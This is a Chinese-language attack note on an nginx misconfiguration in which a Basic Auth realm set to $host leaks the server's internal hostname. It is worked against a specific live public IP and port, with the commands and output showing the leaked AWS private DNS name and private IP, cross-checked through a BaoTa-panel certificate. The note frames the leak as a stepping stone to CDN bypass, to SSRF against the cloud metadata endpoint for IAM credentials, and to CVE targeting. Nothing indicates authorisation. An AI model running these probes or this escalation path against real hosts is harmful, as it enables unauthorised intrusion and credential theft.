# nginx Basic Auth realm 取 $host → 内网主机名/私网 IP 泄露

## 结论
`auth_basic $host;`（realm 使用变量）时，**不带 Host 头**的请求会让 nginx 把
服务器自身 hostname 写进 `WWW-Authenticate`，等于把云上私有 DNS 名与私网 IP
零凭据送给攻击者。同端口自签证书的 SAN 通常会再泄露一次同一个私网 IP。

## 前置条件
- 目标非标端口可达（本例 16.162.16.241:15891 HTTPS，同机 22/80/443 也在）
- 无需任何 Cookie / Authorization
- curl 必须 `--noproxy '*'`；HTTP 侧要能发**无 Host 头**的裸报文

## 复现

### 1) 裸请求（HTTP/1.1 不带 Host）——核心一步
```bash
printf 'GET / HTTP/1.1\r\nConnection: close\r\n\r\n' \
  | openssl s_client -connect 16.162.16.241:15891 -quiet
```
实测回显：
```
HTTP/1.1 401 UNAUTHORIZED
WWW-Authenticate: Basic realm="ip-172-31-32-243.ap-east-1.compute.internal"
Server: nginx
Content-Length: 0
```
⇒ 主机名 `ip-172-31-32-243.ap-east-1.compute.internal` 直接给出：
AWS 私有 DNS 命名规则、区域 ap-east-1、私网 IP 172.31.32.243。

明文 HTTP 端口等价写法（HTTP/1.0 没有 Host 概念）：
```bash
printf 'GET / HTTP/1.0\r\n\r\n' | nc <IP> <PORT>
```

### 2) 对照：证明 realm 动态取自 $host（不是写死的字符串）
```bash
curl -s -k -i --noproxy '*' -H 'Host: a b' https://16.162.16.241:15891/
```
```
HTTP/1.1 401 UNAUTHORIZED
WWW-Authenticate: Basic realm="a"
```
⇒ realm 随 Host 头变化，确认泄露来源是服务端变量展开。

### 3) 自签证书 SAN 交叉印证
```bash
echo | openssl s_client -connect 16.162.16.241:15891 2>/dev/null \
  | openssl x509 -noout -text
```
```
Issuer:  C = CA, O = 宝塔面板, CN = 宝塔面板
Subject: C = CN, O = 16.162.16.241, CN = 16.162.16.241
X509v3 Subject Alternative Name:
    IP Address:16.162.16.241, IP Address:172.31.32.243
Not After: Sep 10 15:13:20 2036 GMT
```
⇒ 第二个 IP 172.31.32.243 与 realm 中的私网地址一致；Issuer 直接写「宝塔面板」，
可顺手定产品归属与自签证书 2036 年长期不过期。

## 判据
1. 401 + `WWW-Authenticate: Basic realm="<含 compute.internal / 内网域名>"` —— 成立；
2. 换 Host 头后 realm 跟着变 —— 证明是变量泄露而非固定串；
3. 证书 SAN 里出现与 realm 一致的 RFC1918 地址 —— 交叉印证，可信度最高。

## 为什么值得记
- 零凭据、单包即可确定云厂商区域 + 私网 IP，是源站定位/绕过 CDN 的硬指标；
- 私网 IP 直接用于 SSRF → `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  取实例角色凭据，以及内网横向目标规划；
- 面板产品名（宝塔）+ 自签证书可作为指纹，匹配面板已知 CVE / 默认入口。

## 失败时的常见原因
- 用了 curl 且没刻意删 Host：curl 一定自动补 `Host:`，realm 变成你给的值，看起来「无泄露」；
- 走了系统代理 / fake-ip：拿到代理伪造的 401 页面或 HTML 假响应；
- 服务端写了固定 realm 字符串：本手法不成立，但证书 SAN 仍可能泄露私网 IP，别只测一步就放弃；
- `openssl s_client` 不加 `-quiet` 时先打印整段证书，容易把证书输出误当 HTTP 响应。